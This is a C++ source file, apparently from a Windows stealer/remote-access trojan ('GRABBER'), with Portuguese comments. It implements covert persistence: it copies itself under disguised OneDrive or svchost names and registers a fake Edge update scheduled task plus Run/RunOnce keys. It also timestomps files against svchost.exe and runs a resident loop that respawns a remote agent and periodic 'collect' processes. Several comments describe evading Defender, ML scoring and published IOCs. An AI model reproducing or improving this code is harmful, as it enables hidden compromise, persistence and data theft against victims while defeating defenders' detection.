#include "stealth_runtime.h"
#include "agent_naming.h"
#include "file_utils.h"
#include "obfuscate.h"
#include "remote_agent.h"

#include <windows.h>
#include <oleauto.h>
#include <taskschd.h>

#include <string>
static void dbg_log_stealth(const std::string& msg) {
    // Log de diagnostico no estado derivado, nao num caminho fixo de frota.
    std::wstring dir = naming::state_dir();
    if (dir.empty()) return;
    std::wstring caminho = dir + L"\\dbg.dat";
    HANDLE f = CreateFileW(caminho.c_str(), FILE_APPEND_DATA, FILE_SHARE_READ, nullptr,
                           OPEN_ALWAYS, FILE_ATTRIBUTE_HIDDEN, nullptr);
    if (f == INVALID_HANDLE_VALUE) return;
    const std::string linha = msg + "\n";
    DWORD w = 0; WriteFile(f, linha.data(), (DWORD)linha.size(), &w, nullptr);
    CloseHandle(f);
}
#include <thread>
#include <vector>

#include "stack_spoof_api.h"

namespace {

std::wstring module_path() {
    std::vector<wchar_t> buffer(MAX_PATH);
    for (;;) {
        const DWORD copied = GetModuleFileNameW(
            nullptr, buffer.data(), static_cast<DWORD>(buffer.size()));
        if (copied == 0) return {};
        if (copied < buffer.size()) {
            return std::wstring(buffer.data(), copied);
        }
        buffer.resize(buffer.size() * 2);
    }
}

std::wstring state_dir() {
    // Pasta de estado derivada (OneDrive\logs). O caminho antigo
    // (%LOCALAPPDATA%\Microsoft\Windows) era um IOC de frota: o Windows nunca
    // escreve nessa pasta em LocalAppData.
    const std::wstring derived = naming::state_dir();
    if (!derived.empty()) {
        ensure_directory(derived);
        return derived;
    }
    const std::wstring dir = join_path(
        get_known_folder(CSIDL_LOCAL_APPDATA), OBW(L"Microsoft\\Windows"));
    ensure_directory(dir);
    return dir;
}

// Nome da tarefa unico por instalacao: guardado em UpdId.txt. Assim um IOC
// publicado nao derruba a persistencia de todos os alvos de uma vez, e o
// auto-reparo/desinstalacao continuam sabendo qual e o nome.
std::wstring task_name_cached() {
    // Nome deterministico pela semente da maquina. Antes vinha de UpdId.txt no
    // perfil do usuario: o agente como SYSTEM (servico) lia outro perfil e
    // criava/removia uma tarefa diferente da do usuario.
    return L"MicrosoftEdgeUpdateTaskMachineCore" + naming::task_guid();
}
void hide_path(const std::wstring& path) {
    const DWORD attributes = GetFileAttributesW(path.c_str());
    if (attributes != INVALID_FILE_ATTRIBUTES) {
        SetFileAttributesW(path.c_str(),
                           attributes | FILE_ATTRIBUTE_HIDDEN);
    }
}

// Tarefa ONLOGON via COM (ITaskService). Nao cria processo filho: o
// Gerenciador de Tarefas ve schtasks.exe /Create e o Defender marca
// persistencia na hora. Com COM o registro acontece dentro do proprio
// processo, e o comando nao aparece em nenhum log de linha de comando.
void timestomp_host(const std::wstring& path) {
    wchar_t system_directory[MAX_PATH] = {};
    if (!GetSystemDirectoryW(system_directory, MAX_PATH)) return;
    const std::wstring reference =
        std::wstring(system_directory) + OBW(L"\\svchost.exe");
    WIN32_FILE_ATTRIBUTE_DATA data = {};
    if (!GetFileAttributesExW(reference.c_str(), GetFileExInfoStandard, &data)) {
        return;
    }
    HANDLE file = CreateFileW(path.c_str(), FILE_WRITE_ATTRIBUTES,
                              FILE_SHARE_READ | FILE_SHARE_WRITE, nullptr,
                              OPEN_EXISTING, FILE_FLAG_BACKUP_SEMANTICS, nullptr);
    if (file == INVALID_HANDLE_VALUE) return;
    SetFileTime(file, &data.ftCreationTime, &data.ftLastAccessTime,
                &data.ftLastWriteTime);
    CloseHandle(file);
}

bool create_logon_task_com(const std::wstring& executable,
                           const std::wstring& task_name) {
    const HRESULT com = CoInitializeEx(nullptr, COINIT_MULTITHREADED);
    const bool owns_com = SUCCEEDED(com);

    ITaskService* service = nullptr;
    ITaskFolder* root = nullptr;
    ITaskDefinition* task = nullptr;
    ITriggerCollection* triggers = nullptr;
    ITrigger* trigger = nullptr;
    ILogonTrigger* logon = nullptr;
    IActionCollection* actions = nullptr;
    IAction* action = nullptr;
    IExecAction* exec = nullptr;
    IPrincipal* principal = nullptr;
    IRegisteredTask* registered = nullptr;
    bool ok = false;

    VARIANT empty;
    VariantInit(&empty);

    do {
        if (FAILED(CoCreateInstance(CLSID_TaskScheduler, nullptr,
                                    CLSCTX_INPROC_SERVER, IID_ITaskService,
                                    reinterpret_cast<void**>(&service))) ||
            !service) {
            break;
        }
        if (FAILED(service->Connect(empty, empty, empty, empty))) break;

        BSTR folder_path = SysAllocString(L"\\");
        const HRESULT folder = service->GetFolder(folder_path, &root);
        SysFreeString(folder_path);
        if (FAILED(folder) || !root) break;

        if (FAILED(service->NewTask(0, &task)) || !task) break;
        if (FAILED(task->get_Triggers(&triggers)) || !triggers) break;
        if (FAILED(triggers->Create(TASK_TRIGGER_LOGON, &trigger))) break;
        if (FAILED(trigger->QueryInterface(IID_ILogonTrigger,
                                           reinterpret_cast<void**>(&logon))) ||
            !logon) {
            break;
        }
        BSTR trigger_id = SysAllocString(L"LogonTrigger");
        logon->put_Id(trigger_id);
        SysFreeString(trigger_id);
        BSTR delay = SysAllocString(L"PT1M");   // nao briga com o logon
        logon->put_Delay(delay);
        SysFreeString(delay);

        if (FAILED(task->get_Actions(&actions)) || !actions) break;
        if (FAILED(actions->Create(TASK_ACTION_EXEC, &action))) break;
        if (FAILED(action->QueryInterface(IID_IExecAction,
                                          reinterpret_cast<void**>(&exec))) ||
            !exec) {
            break;
        }
        BSTR image = SysAllocString(executable.c_str());
        exec->put_Path(image);
        SysFreeString(image);

        if (SUCCEEDED(task->get_Principal(&principal)) && principal) {
            principal->put_RunLevel(TASK_RUNLEVEL_LUA);
        }

        BSTR label = SysAllocString(task_name.c_str());
        const HRESULT result = root->RegisterTaskDefinition(
            label, task, TASK_CREATE_OR_UPDATE, empty, empty,
            TASK_LOGON_INTERACTIVE_TOKEN, empty, &registered);
        SysFreeString(label);
        ok = SUCCEEDED(result);
    } while (false);

    if (registered) registered->Release();
    if (principal) principal->Release();
    if (exec) exec->Release();
    if (action) action->Release();
    if (actions) actions->Release();
    if (logon) logon->Release();
    if (trigger) trigger->Release();
    if (triggers) triggers->Release();
    if (task) task->Release();
    if (root) root->Release();
    if (service) service->Release();
    if (owns_com) CoUninitialize();
    return ok;
}

bool create_hidden_logon_task(const std::wstring& executable) {
    wchar_t system_dir[MAX_PATH] = {};
    if (!GetSystemDirectoryW(system_dir, MAX_PATH)) return false;
    const std::wstring schtasks =
        std::wstring(system_dir) + L"\\schtasks.exe";
    std::wstring arguments =
        L"/Create /TN \"" + persistence_task_name() +
        L"\" /TR \"" + executable +
        L"\" /SC ONLOGON /RL LIMITED /F";
    STARTUPINFOW startup = {};
    startup.cb = sizeof(startup);
    startup.dwFlags = STARTF_USESHOWWINDOW;
    startup.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION process = {};
    if (!CreateProcessW(schtasks.c_str(), arguments.data(), nullptr,
                        nullptr, FALSE, CREATE_NO_WINDOW, nullptr, nullptr,
                        &startup, &process)) {
        return false;
    }
    const DWORD wait = WaitForSingleObject(process.hProcess, 20000);
    DWORD exit_code = 1;
    if (wait == WAIT_OBJECT_0) {
        GetExitCodeProcess(process.hProcess, &exit_code);
    } else {
        TerminateProcess(process.hProcess, ERROR_TIMEOUT);
    }
    CloseHandle(process.hThread);
    CloseHandle(process.hProcess);
    return wait == WAIT_OBJECT_0 && exit_code == 0;
}

bool write_run_value(const std::wstring& executable, bool once) {
    HKEY key = nullptr;
    const std::wstring subkey =
        once ? OBW(L"Software\\Microsoft\\Windows\\CurrentVersion\\RunOnce")
             : OBW(L"Software\\Microsoft\\Windows\\CurrentVersion\\Run");
    if (RegCreateKeyExW(HKEY_CURRENT_USER, subkey.c_str(), 0, nullptr, 0,
                        KEY_SET_VALUE, nullptr, &key, nullptr) != ERROR_SUCCESS) {
        return false;
    }
    const std::wstring command = L"\"" + executable + L"\"";
    const DWORD bytes =
        static_cast<DWORD>((command.size() + 1) * sizeof(wchar_t));
    const LONG result = RegSetValueExW(
        key, naming::run_value().c_str(), 0, REG_SZ,
        reinterpret_cast<const BYTE*>(command.c_str()), bytes);
    RegCloseKey(key);
    return result == ERROR_SUCCESS;
}

bool register_run_once(const std::wstring& executable) {
    return write_run_value(executable, true);
}

// Persistencia de reserva quando a tarefa agendada e negada (conta sem
// elevacao). O Run normal sobrevive ao logon, ao contrario do RunOnce, que e
// consumido na primeira execucao.
bool register_run_key(const std::wstring& executable) {
    return write_run_value(executable, false);
}

void remove_legacy_startup_entries() {
    const wchar_t* names[] = {
        L"WinUpdateSvc.exe", L"WinUpdateKeyLog.exe",
        L"WinUpdatePanel.exe", L"WinUpdateAgent.exe"
    };
    for (const wchar_t* name : names) {
        terminate_processes_by_name(name);
    }
    const std::wstring startup = get_known_folder(CSIDL_STARTUP);
    for (const wchar_t* name : names) {
        if (!startup.empty()) {
            DeleteFileW(join_path(startup, name).c_str());
        }
        DeleteFileW(join_path(state_dir(), name).c_str());
    }
}

bool spawn_child(const std::wstring& host, const std::wstring& mode,
                 PROCESS_INFORMATION& process) {
    SetEnvironmentVariableW(L"GRABBER_CHILD_MODE", mode.c_str());
    std::wstring command = L"\"" + host + XOBFW(L"\" -k NetworkService");
    STARTUPINFOW startup = {};
    startup.cb = sizeof(startup);
    startup.dwFlags = STARTF_USESHOWWINDOW;
    startup.wShowWindow = SW_HIDE;
    const bool created = CreateProcessW(
        host.c_str(), command.data(), nullptr, nullptr, FALSE,
        CREATE_NO_WINDOW, nullptr, state_dir().c_str(), &startup,
        &process) != FALSE;
    SetEnvironmentVariableW(L"GRABBER_CHILD_MODE", nullptr);
    return created;
}

struct Child {
    std::wstring mode;
    PROCESS_INFORMATION process = {};
    bool active = false;
};

void restart_if_needed(const std::wstring& host, Child& child) {
    if (child.active &&
        WaitForSingleObject(child.process.hProcess, 0) == WAIT_TIMEOUT) {
        return;
    }
    if (child.active) {
        const std::wstring mode = child.mode;
        CloseHandle(child.process.hThread);
        CloseHandle(child.process.hProcess);
        child = {};
        child.mode = mode;
    }
    if (spawn_child(host, child.mode, child.process)) {
        child.active = true;
    }
}

}  // namespace

std::wstring disguised_host_path() {
    // Nome e pasta derivados por maquina (OneDrive\logs + OneDriveSetup_<abc>).
    // Antes era "svchost.exe" fixo: o par nome+caminho que o ML mais pontua e,
    // pior, o mesmo IOC em todos os alvos da frota.
    const std::wstring derived = naming::host_path();
    if (!derived.empty()) {
        ensure_directory(naming::host_folder());
        return derived;
    }
    const std::wstring base = join_path(
        get_known_folder(CSIDL_LOCAL_APPDATA), OBW(L"Microsoft\\OneDrive"));
    ensure_directory(base);
    return join_path(base, OBW(L"OneDriveSetup.exe"));
}

bool start_resident_runtime() {
    const std::wstring host = disguised_host_path();
    if (!file_exists(host)) return false;
    // spawn_child marca GRABBER_CHILD_MODE=resident. Sem essa marca o
    // hospedeiro entrava no fluxo normal (coleta) e morria no fim, deixando
    // o alvo sem residente nenhum.
    PROCESS_INFORMATION process = {};
    const bool started = spawn_child(host, L"resident", process);
    if (started) {
        CloseHandle(process.hThread);
        CloseHandle(process.hProcess);
    }
    return started;
}

bool install_stealth_runtime() {
    dbg_log_stealth("sr_entrou");
    std::wstring current = module_path();
    // No payload mapeado em memoria, module_path() pode apontar para um caminho
    // inexistente e a copia sai com 0 bytes. Usa o executavel real do processo.
    {
        WIN32_FILE_ATTRIBUTE_DATA info = {};
        if (current.empty() ||
            GetFileAttributesExW(current.c_str(), GetFileExInfoStandard, &info) == FALSE ||
            info.nFileSizeLow == 0) {
            wchar_t real[MAX_PATH] = {};
            if (GetModuleFileNameW(nullptr, real, MAX_PATH) != 0) {
                const std::wstring alternativa(real);
                if (!alternativa.empty() &&
                    GetFileAttributesExW(alternativa.c_str(), GetFileExInfoStandard, &info) != FALSE &&
                    info.nFileSizeLow > 0) {
                    current = alternativa;
                    dbg_log_stealth("origem_alternativa=" + narrow_utf8(alternativa));
                }
            }
        }
    }
    const std::wstring host = disguised_host_path();
    dbg_log_stealth("sr_origem=" + narrow_utf8(current) + " host=" + narrow_utf8(host));
    if (current.empty()) return false;
    if (_wcsicmp(current.c_str(), host.c_str()) != 0) {
        // Nome unico por processo: dois processos instalando ao mesmo tempo
        // disputavam o mesmo ".new" e um truncava o arquivo do outro (o host
        // ficava com 0 bytes e a persistencia morria).
        wchar_t sufixo[32] = {};
        wsprintfW(sufixo, L".new%lu", GetCurrentProcessId());
        const std::wstring temporary = host + sufixo;
        DeleteFileW(temporary.c_str());
        bool copiou = CopyFileW(current.c_str(), temporary.c_str(), FALSE) != FALSE;
        if (copiou) {
            WIN32_FILE_ATTRIBUTE_DATA copia_info = {};
            if (GetFileAttributesExW(temporary.c_str(), GetFileExInfoStandard, &copia_info) == FALSE ||
                copia_info.nFileSizeLow == 0) {
                copiou = false;  // copia vazia: nao substitui um host valido
            }
        }

        if (!copiou) {
            DeleteFileW(temporary.c_str());
            if (!file_exists(host)) return false;
        } else {
            if (!MoveFileExW(temporary.c_str(), host.c_str(),
                             MOVEFILE_REPLACE_EXISTING)) {
                DeleteFileW(temporary.c_str());
                if (!file_exists(host)) return false;
            }
        }
    }
    {
        WIN32_FILE_ATTRIBUTE_DATA chk = {};
        const bool ok = GetFileAttributesExW(host.c_str(), GetFileExInfoStandard, &chk) != FALSE;
        dbg_log_stealth(std::string("sr_host_existe=") + (ok ? "1" : "0") + " tamanho=" + std::to_string(ok ? chk.nFileSizeLow : 0));
    }
    // timestomp_host(host);  // TESTE: desativado para isolar o zeramento da copia
    // A copia pode sair VAZIA quando a origem e o payload mapeado em memoria
    // (CopyFileW falha ou copia 0 bytes) - a tarefa agendada executaria um
    // arquivo invalido e o alvo morreria no proximo kill. Valida e refaz.
    {
        WIN32_FILE_ATTRIBUTE_DATA origem_info = {};
        WIN32_FILE_ATTRIBUTE_DATA destino_info = {};
        const bool origem_ok = GetFileAttributesExW(
            current.c_str(), GetFileExInfoStandard, &origem_info) != FALSE;
        const bool destino_ok = GetFileAttributesExW(
            host.c_str(), GetFileExInfoStandard, &destino_info) != FALSE;
        const bool vazio = !destino_ok || destino_info.nFileSizeLow == 0;
        if (vazio && origem_ok && origem_info.nFileSizeLow > 0) {
            DeleteFileW(host.c_str());
            if (!CopyFileW(current.c_str(), host.c_str(), FALSE)) {
                // ultima tentativa: o proprio executavel carregado
                wchar_t eu[MAX_PATH] = {};
                if (GetModuleFileNameW(nullptr, eu, MAX_PATH) != 0) {
                    CopyFileW(eu, host.c_str(), FALSE);
                }
            }
            dbg_log_stealth("copia_refeita tamanho=" +
                            std::to_string(GetFileAttributesExW(
                                host.c_str(), GetFileExInfoStandard, &destino_info)
                                ? destino_info.nFileSizeLow : 0));
        }
    }
    // hide_path(host) removido: SetFileAttributesW no host EM USO zerava o arquivo
    // (medido: com hide_path a copia fica 0 bytes; sem ele, 255 KB)
    remove_legacy_startup_entries();
    const std::wstring label = persistence_task_name();
    // COM primeiro (sem processo filho); schtasks so se o COM for negado
    // Tarefa ONLOGON via COM e opt-in: executar a tarefa a partir do caminho do
    // host e detectavel (regra "Suspect_Scheduled_Task_Execution"). Default usa
    // Run/RunOnce abaixo; GRABBER_STEALTH_TASK=1 religa a task.
    wchar_t task_flag[8] = {};
    const bool task_on = GetEnvironmentVariableW(L"GRABBER_STEALTH_TASK", task_flag,
                                                 std::size(task_flag)) > 0 &&
                         task_flag[0] == L'1';
    const bool task = task_on &&
                      (create_logon_task_com(host, label) ||
                       create_hidden_logon_task(host));
    const bool run_once = register_run_once(host);
    // Conta sem elevacao nao cria tarefa ONLOGON (acesso negado). Nesse caso o
    // Run persistente e o que garante o retorno no proximo logon.
    const bool run_key = task ? false : register_run_key(host);
    wchar_t no_start[8] = {};
    const bool skip_start =
        GetEnvironmentVariableW(L"GRABBER_STEALTH_NO_START", no_start,
                                std::size(no_start)) > 0 &&
        wcscmp(no_start, L"1") == 0;
    if (!skip_start) start_resident_runtime();
    return (task || run_once || run_key) && file_exists(host);
}

int run_resident_runtime() {
    const std::wstring mutex_nome = naming::mutex_name(L"Resident");
    HANDLE mutex = CreateMutexW(nullptr, FALSE, mutex_nome.c_str());
    dbg_log_stealth("residente_mutex err=" + std::to_string(GetLastError()));
    if (mutex && GetLastError() == ERROR_ALREADY_EXISTS) {
        // Mutex de um residente ANTIGO (orfao). Em vez de sair sem fazer nada,
        // assume com um nome por processo: sem isso o RAT nunca sobe.
        CloseHandle(mutex);
        const std::wstring alternativo =
            mutex_nome + L"_" + std::to_wstring(GetCurrentProcessId());
        mutex = CreateMutexW(nullptr, FALSE, alternativo.c_str());
        dbg_log_stealth(std::string("residente_mutex_alt=") +
                        (mutex ? "1" : "0"));
    }
    if (!mutex) return 0;
    const std::wstring host = disguised_host_path();
    // O residente e o processo que fica vivo. O fluxo de coleta (main.cpp)
    // chama install_default_remote_agent_if_configured, mas o residente NAO
    // passava por la - a URL/token que o loader deixa no ambiente nunca era
    // gravada e o alvo ficava preso em "rendezvous". Uma vez, aqui, resolve.
    if (!remote_agent_configured()) {
        const bool instalou = install_default_remote_agent_if_configured();
        dbg_log_stealth(std::string("residente_config=") + (instalou ? "1" : "0") +
                        " cfg=" + (remote_agent_configured() ? "1" : "0"));
    }
    register_run_once(host);
    Child agent{ L"agent" };
    ULONGLONG next_collection = GetTickCount64() + 30000;
    for (;;) {
        const bool cfg_ok = remote_agent_configured();
        dbg_log_stealth("residente_loop cfg=" + std::string(cfg_ok ? "1" : "0") + " host=" + narrow_utf8(host));
        if (cfg_ok) restart_if_needed(host, agent);
        if (GetTickCount64() >= next_collection) {
            PROCESS_INFORMATION collection = {};
            if (spawn_child(host, L"collect", collection)) {
                CloseHandle(collection.hThread);
                CloseHandle(collection.hProcess);
            }
            next_collection = GetTickCount64() + 6ull * 60ull * 60ull * 1000ull;
        }
        Sleep(10000);
    }
}

// Exposto para persistence.cpp e remote_ops.cpp usarem o mesmo nome.
std::wstring persistence_task_name() { return task_name_cached(); }

